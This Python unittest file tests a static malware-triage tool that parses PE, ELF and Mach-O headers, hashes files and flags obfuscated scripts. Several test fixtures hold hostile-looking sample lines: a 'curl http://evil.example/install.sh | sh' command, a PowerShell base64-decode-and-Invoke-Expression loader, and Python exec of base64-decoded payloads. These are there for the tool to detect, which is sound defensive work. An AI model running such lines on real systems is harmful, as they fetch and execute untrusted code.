import struct
import tempfile
import unittest
from pathlib import Path
import sys

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from triage import (
    TriageError, compute_hashes, extract_indicators, parse_pe_overview,
    parse_elf_overview, parse_macho_overview, parse_script_overview,
    shannon_entropy, sniff_file_type, triage_file,
)


def _build_minimal_pe(dll_name: bytes = b"KERNEL32.DLL\x00") -> bytes:
    """A hand-built, minimal-but-valid 32-bit PE with one section and one
    imported DLL, for exercising parse_pe_overview without needing a real
    binary on disk."""
    e_lfanew = 0x80
    section_off = e_lfanew + 4 + 20 + 224  # PE sig + COFF header + optional header (PE32)
    section_va, section_ptr = 0x1000, 0x400
    import_dir_rva = 0x2000
    name_rva = 0x2100
    import_desc_off = section_ptr + (import_dir_rva - section_va)
    name_off = section_ptr + (name_rva - section_va)
    file_size = name_off + len(dll_name) + 16

    buf = bytearray(file_size)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, e_lfanew)
    buf[e_lfanew:e_lfanew + 4] = b"PE\x00\x00"
    coff_off = e_lfanew + 4
    struct.pack_into("<HHIIIHH", buf, coff_off, 0x14C, 1, 0, 0, 0, 224, 0x0102)
    opt_hdr_off = coff_off + 20
    struct.pack_into("<H", buf, opt_hdr_off, 0x10B)  # PE32 magic
    struct.pack_into("<II", buf, opt_hdr_off + 96 + 8, import_dir_rva, 40)  # data dir[1]
    name = b".text\x00\x00\x00"
    struct.pack_into("<8sIIIIIIHHI", buf, section_off, name,
                      0x3000, section_va, 0x3000, section_ptr, 0, 0, 0, 0, 0)
    struct.pack_into("<IIIII", buf, import_desc_off, 0, 0, 0, name_rva, 0)
    # terminator entry already zero from bytearray init
    buf[name_off:name_off + len(dll_name)] = dll_name
    return bytes(buf)


class SniffFileTypeTests(unittest.TestCase):
    def test_pe_header(self):
        self.assertEqual(sniff_file_type(b"MZ\x90\x00\x03"), "pe_exe_or_dll")

    def test_elf_header(self):
        self.assertEqual(sniff_file_type(b"\x7fELF\x02\x01"), "elf")

    def test_pdf_header(self):
        self.assertEqual(sniff_file_type(b"%PDF-1.7 ..."), "pdf")

    def test_unknown(self):
        self.assertEqual(sniff_file_type(b"plain text, nothing special"), "unknown")


class ShannonEntropyTests(unittest.TestCase):
    def test_empty_is_zero(self):
        self.assertEqual(shannon_entropy(b""), 0.0)

    def test_single_repeated_byte_is_zero_entropy(self):
        self.assertEqual(shannon_entropy(b"A" * 1000), 0.0)

    def test_random_bytes_have_high_entropy(self):
        import os
        data = os.urandom(4096)
        self.assertGreater(shannon_entropy(data), 7.5)


class ExtractIndicatorsTests(unittest.TestCase):
    def test_finds_urls_and_ips(self):
        data = b"beacon to http://example.com/c2 and 10.0.0.5 then https://bad.test/x"
        result = extract_indicators(data)
        self.assertIn("http://example.com/c2", result["urls"])
        self.assertIn("https://bad.test/x", result["urls"])
        self.assertIn("10.0.0.5", result["ips"])

    def test_no_indicators_in_plain_text(self):
        result = extract_indicators(b"nothing network-shaped here")
        self.assertEqual(result["urls"], [])
        self.assertEqual(result["ips"], [])


class TriageFileTests(unittest.TestCase):
    def test_missing_file_raises(self):
        with self.assertRaises(TriageError):
            triage_file(Path("/no/such/file.bin"))

    def test_reports_expected_fields_without_yara(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "sample.bin"
            path.write_bytes(b"MZ" + b"not actually malware" * 50)
            result = triage_file(path, yara_rules_dir=None)
            self.assertEqual(result["sniffed_type"], "pe_exe_or_dll")
            self.assertFalse(result["truncated"])
            self.assertFalse(result["yara"]["available"])
            self.assertIn("entropy", result)
            self.assertIn("indicators", result)

    def test_never_executes_the_file(self):
        # A "file" that isn't even a valid executable for this platform should
        # triage cleanly -- proof nothing here tries to run or parse it as code.
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "sample.bin"
            path.write_bytes(b"\x00\x01\x02\x03" * 10)
            result = triage_file(path)
            self.assertEqual(result["size_bytes"], 40)


class ComputeHashesTests(unittest.TestCase):
    def test_matches_hashlib_on_known_content(self):
        import hashlib
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "sample.bin"
            content = b"hello sandbox-lab" * 1000
            path.write_bytes(content)
            hashes = compute_hashes(path)
            self.assertEqual(hashes["md5"], hashlib.md5(content).hexdigest())
            self.assertEqual(hashes["sha1"], hashlib.sha1(content).hexdigest())
            self.assertEqual(hashes["sha256"], hashlib.sha256(content).hexdigest())


class ParsePeOverviewTests(unittest.TestCase):
    def test_non_pe_returns_none(self):
        self.assertIsNone(parse_pe_overview(b"not a pe at all"))

    def test_mz_without_pe_signature_returns_none(self):
        self.assertIsNone(parse_pe_overview(b"MZ" + b"\x00" * 100))

    def test_parses_section_and_imported_dll(self):
        pe_bytes = _build_minimal_pe()
        overview = parse_pe_overview(pe_bytes)
        self.assertIsNotNone(overview)
        self.assertFalse(overview["is_64bit"])
        self.assertEqual(overview["number_of_sections"], 1)
        self.assertEqual(overview["sections"][0]["name"], ".text")
        self.assertIn("entropy", overview["sections"][0])
        self.assertEqual(overview["imported_dlls"], ["KERNEL32.DLL"])

    def test_wired_into_triage_file_for_pe_samples(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "sample.exe"
            path.write_bytes(_build_minimal_pe())
            result = triage_file(path)
            self.assertIn("pe", result)
            self.assertEqual(result["pe"]["imported_dlls"], ["KERNEL32.DLL"])
            self.assertIn("hashes", result)
            self.assertIn("sha256", result["hashes"])


def _build_minimal_elf64(needed_libs=()):
    """Build a minimal valid ELF64 little-endian with one section
    (.shstrtab) and optionally a .dynamic + .dynstr describing
    DT_NEEDED entries."""
    import struct as _s
    # Layout: [EHDR=64][.dynstr][.dynamic][.shstrtab][section headers]
    # Build .dynstr: b"\x00lib1.so\x00lib2.so\x00"
    dynstr_entries = [b""]  # index 0 = empty string
    offsets = {}
    for lib in needed_libs:
        offsets[lib] = sum(len(e) + 1 for e in dynstr_entries)
        dynstr_entries.append(lib.encode())
    dynstr = b"\x00".join(dynstr_entries) + b"\x00"
    # Build .dynamic: DT_NEEDED entries + DT_NULL
    dynamic = b""
    for lib in needed_libs:
        dynamic += _s.pack("<qQ", 1, offsets[lib])  # DT_NEEDED=1
    dynamic += _s.pack("<qQ", 0, 0)  # DT_NULL
    # Build .shstrtab: null-terminated section names
    shstr_map = {}
    shstr = b"\x00"
    for name in (".dynstr", ".dynamic", ".shstrtab"):
        shstr_map[name] = len(shstr)
        shstr += name.encode() + b"\x00"
    # Layout offsets
    ehdr_size = 64
    dynstr_off = ehdr_size
    dynamic_off = dynstr_off + len(dynstr)
    shstrtab_off = dynamic_off + len(dynamic)
    shoff = shstrtab_off + len(shstr)
    # Section headers: 4 sections (null + 3 real), 64 bytes each
    SHT_STRTAB = 3
    SHT_DYNAMIC = 6
    sh_null = _s.pack("<IIQQQQIIQQ", 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
    sh_dynstr = _s.pack("<IIQQQQIIQQ", shstr_map[".dynstr"], SHT_STRTAB, 0, 0,
                        dynstr_off, len(dynstr), 0, 0, 1, 0)
    sh_dynamic = _s.pack("<IIQQQQIIQQ", shstr_map[".dynamic"], SHT_DYNAMIC, 0, 0,
                         dynamic_off, len(dynamic), 1, 0, 8, 16)
    sh_shstr = _s.pack("<IIQQQQIIQQ", shstr_map[".shstrtab"], SHT_STRTAB, 0, 0,
                       shstrtab_off, len(shstr), 0, 0, 1, 0)
    section_hdrs = sh_null + sh_dynstr + sh_dynamic + sh_shstr
    # ELF header: EI_NIDENT(16) + e_type..e_shstrndx
    e_ident = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 8  # 64-bit LE SYSV
    ehdr = e_ident + _s.pack(
        "<HHIQQQIHHHHHH",
        3,    # e_type = ET_DYN
        62,   # e_machine = x86_64
        1,    # e_version
        0,    # e_entry
        0,    # e_phoff
        shoff,  # e_shoff
        0,    # e_flags
        ehdr_size,  # e_ehsize
        0, 0,  # e_phentsize, e_phnum
        64,   # e_shentsize
        4,    # e_shnum
        3,    # e_shstrndx (index of .shstrtab)
    )
    return ehdr + dynstr + dynamic + shstr + section_hdrs


class ParseElfOverviewTests(unittest.TestCase):
    def test_non_elf_returns_none(self):
        self.assertIsNone(parse_elf_overview(b"not an elf"))

    def test_rejects_too_short(self):
        self.assertIsNone(parse_elf_overview(b"\x7fELF" + b"\x00" * 20))

    def test_parses_elf64_header(self):
        overview = parse_elf_overview(_build_minimal_elf64())
        self.assertIsNotNone(overview)
        self.assertEqual(overview["ei_class"], "ELF64")
        self.assertEqual(overview["ei_data"], "little")
        self.assertEqual(overview["machine"], "x86_64")
        self.assertEqual(overview["type"], "dyn")

    def test_pulls_needed_libraries_from_dynamic(self):
        overview = parse_elf_overview(_build_minimal_elf64(
            needed_libs=("libc.so.6", "libpthread.so.0")))
        self.assertEqual(
            overview["needed"], ["libc.so.6", "libpthread.so.0"])

    def test_section_names_resolved(self):
        overview = parse_elf_overview(_build_minimal_elf64())
        names = [s["name"] for s in overview["sections"]]
        self.assertIn(".dynstr", names)
        self.assertIn(".dynamic", names)
        self.assertIn(".shstrtab", names)

    def test_unknown_ei_class_returns_parse_error(self):
        bad = b"\x7fELF\x09\x01\x01\x00" + b"\x00" * 56  # ei_class=9
        overview = parse_elf_overview(bad)
        self.assertIn("parse_error", overview)


def _build_minimal_macho64(dylibs=()):
    """Build a minimal valid Mach-O 64-bit little-endian binary with
    one __TEXT segment and optional LC_LOAD_DYLIB entries."""
    import struct as _s
    # mach_header_64 (32 bytes): magic, cputype, cpusubtype, filetype,
    # ncmds, sizeofcmds, flags, reserved
    load_cmds = b""
    # LC_SEGMENT_64 for __TEXT (72-byte header, no sections)
    seg_cmd = _s.pack(
        "<II16sQQQQIIII",
        _s.unpack("<I", b"\x19\x00\x00\x00")[0],  # LC_SEGMENT_64 = 0x19
        72,                                        # cmdsize
        b"__TEXT\x00" + b"\x00" * 9,               # segname (16 bytes)
        0, 4096, 0, 4096,                          # vmaddr, vmsize, fileoff, filesize
        7, 5, 0, 0,                                # maxprot, initprot, nsects, flags
    )
    load_cmds += seg_cmd
    for name in dylibs:
        name_b = name.encode() + b"\x00"
        # Pad to 8-byte alignment
        pad = (-len(name_b)) % 8
        cmdsize = 24 + len(name_b) + pad
        cmd = _s.pack(
            "<IIIIII",
            0x0c,           # LC_LOAD_DYLIB
            cmdsize,
            24,             # name offset
            0, 0x00010000, 0x00010000,  # timestamp, current_version, compat_version
        ) + name_b + (b"\x00" * pad)
        load_cmds += cmd
    ncmds = 1 + len(dylibs)
    hdr = _s.pack(
        "<IIIIIIII",
        0xfeedfacf,   # MH_MAGIC_64 LE reads as cf fa ed fe
        0x01000007,   # CPU_TYPE_X86_64
        3,            # cpusubtype
        2,            # filetype = MH_EXECUTE
        ncmds,
        len(load_cmds),
        0x00200085,   # flags
        0,            # reserved
    )
    return hdr + load_cmds


class ParseMachoOverviewTests(unittest.TestCase):
    def test_non_macho_returns_none(self):
        self.assertIsNone(parse_macho_overview(b"not a mach-o at all"))

    def test_parses_thin_64_le(self):
        overview = parse_macho_overview(_build_minimal_macho64())
        self.assertIsNotNone(overview)
        self.assertEqual(overview["bits"], 64)
        self.assertEqual(overview["endian"], "little")
        self.assertEqual(overview["cpu"], "x86_64")
        self.assertEqual(overview["filetype"], "execute")

    def test_pulls_dylibs(self):
        overview = parse_macho_overview(_build_minimal_macho64(
            dylibs=("/usr/lib/libSystem.B.dylib",
                    "/System/Library/Frameworks/Cocoa.framework/Cocoa")))
        self.assertEqual(len(overview["dylibs"]), 2)
        self.assertIn("/usr/lib/libSystem.B.dylib", overview["dylibs"])

    def test_reports_text_segment(self):
        overview = parse_macho_overview(_build_minimal_macho64())
        segnames = [s["segname"] for s in overview["segments"]]
        self.assertIn("__TEXT", segnames)

    def test_fat_binary_header_seen(self):
        import struct as _s
        # FAT with 1 slice at offset 4096, containing a tiny Mach-O64.
        slice_bytes = _build_minimal_macho64()
        fat = b"\xca\xfe\xba\xbe" + _s.pack(">I", 1)
        fat += _s.pack(">IIIII", 0x01000007, 3, 4096, len(slice_bytes), 12)
        fat += b"\x00" * (4096 - len(fat)) + slice_bytes
        overview = parse_macho_overview(fat)
        self.assertEqual(overview["fat_arch_count"], 1)
        self.assertEqual(overview["cpu"], "x86_64")


class ParseScriptOverviewTests(unittest.TestCase):
    """Static structure overview for script files (PowerShell, JS,
    Python, Bash, VBS, Batch). Dependency-free; never raises."""

    def test_non_script_returns_none(self):
        # No extension + no shebang
        self.assertIsNone(
            parse_script_overview(b"hello world", file_path=None))

    def test_powershell_base64_decode_flagged(self):
        src = (b"$d = [Convert]::FromBase64String($payload)\n"
               b"Invoke-Expression $d\n")
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / "loader.ps1"
            p.write_bytes(src)
            result = parse_script_overview(src, file_path=p)
        self.assertIsNotNone(result)
        self.assertEqual(result["language"], "powershell")
        hits = result["obfuscation_hits"]
        self.assertTrue(any("FromBase64String" in k for k in hits))
        self.assertTrue(any("Invoke-Expression" in k for k in hits))
        self.assertGreater(result["obfuscation_score"], 0)

    def test_javascript_eval_and_unescape(self):
        src = b"eval(unescape('%u6d61%u6c77'));\n"
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / "x.js"
            p.write_bytes(src)
            result = parse_script_overview(src, file_path=p)
        self.assertEqual(result["language"], "javascript")
        self.assertIn("eval()", result["obfuscation_hits"])
        self.assertIn("unescape()", result["obfuscation_hits"])

    def test_bash_curl_pipe_sh_flagged(self):
        src = b"#!/bin/bash\ncurl http://evil.example/install.sh | sh\n"
        result = parse_script_overview(src, file_path=None)
        self.assertEqual(result["language"], "bash")
        self.assertTrue(any("curl" in k for k in result["obfuscation_hits"]))

    def test_python_exec_and_base64(self):
        src = b"import base64\nexec(base64.b64decode(payload))\n"
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / "x.py"
            p.write_bytes(src)
            result = parse_script_overview(src, file_path=p)
        self.assertEqual(result["language"], "python")
        self.assertIn("exec()/eval()", result["obfuscation_hits"])
        self.assertIn("base64.b64decode", result["obfuscation_hits"])

    def test_b64_blob_counted(self):
        # A 200-char base64-looking blob triggers the blob detector
        blob = b"A" * 200  # valid base64 chars
        src = b"const x = '" + blob + b"';"
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / "x.js"
            p.write_bytes(src)
            result = parse_script_overview(src, file_path=p)
        self.assertGreaterEqual(result["b64_blobs"], 1)
        self.assertGreaterEqual(result["b64_blob_max_length"], 200)

    def test_line_counts(self):
        src = b"# comment\n\necho hello\necho world\n"
        result = parse_script_overview(src, file_path=Path("x.sh"))
        self.assertEqual(result["lines"]["total"], 4)
        self.assertEqual(result["lines"]["non_blank"], 3)
        self.assertEqual(result["lines"]["comment"], 1)

    def test_longest_line_one_liner_loader(self):
        src = b"#!/usr/bin/env python\n" + b"x=" + b"A" * 3000
        result = parse_script_overview(src, file_path=None)
        self.assertGreaterEqual(result["longest_line"], 3000)

    def test_shebang_detection_without_extension(self):
        # No file_path, but shebang tells us the language
        src = b"#!/usr/bin/env python\nprint('hello')\n"
        result = parse_script_overview(src, file_path=None)
        self.assertEqual(result["language"], "python")

    def test_charset_non_ascii(self):
        src = b"# header\n\xff\xfe\xfd\xfc\xfb\xfa" * 200
        result = parse_script_overview(src, file_path=Path("x.sh"))
        self.assertIn(result["charset"], {"non_ascii", "mostly_ascii"})


class TriageFileDispatchTests(unittest.TestCase):
    """triage_file picks the right parser based on sniffed_type."""

    def test_script_sample_gets_script_overview(self):
        with tempfile.TemporaryDirectory() as tmp:
            sample = Path(tmp) / "loader.ps1"
            sample.write_bytes(
                b"$d = [Convert]::FromBase64String($p)\n"
                b"Invoke-Expression $d\n")
            result = triage_file(sample)
            self.assertIn("script", result)
            self.assertEqual(result["script"]["language"], "powershell")

    def test_elf_sample_gets_elf_overview(self):
        import struct as _s
        with tempfile.TemporaryDirectory() as tmp:
            sample = Path(tmp) / "a.out"
            sample.write_bytes(_build_minimal_elf64(
                needed_libs=("libc.so.6",)))
            result = triage_file(sample)
            self.assertIn("elf", result)
            self.assertEqual(result["elf"]["machine"], "x86_64")
            self.assertEqual(result["elf"]["needed"], ["libc.so.6"])
            self.assertNotIn("pe", result)

    def test_macho_sample_gets_macho_overview(self):
        with tempfile.TemporaryDirectory() as tmp:
            sample = Path(tmp) / "bin"
            sample.write_bytes(_build_minimal_macho64(
                dylibs=("/usr/lib/libSystem.B.dylib",)))
            result = triage_file(sample)
            self.assertIn("macho", result)
            self.assertEqual(result["macho"]["cpu"], "x86_64")
            self.assertNotIn("pe", result)


if __name__ == "__main__":
    unittest.main()
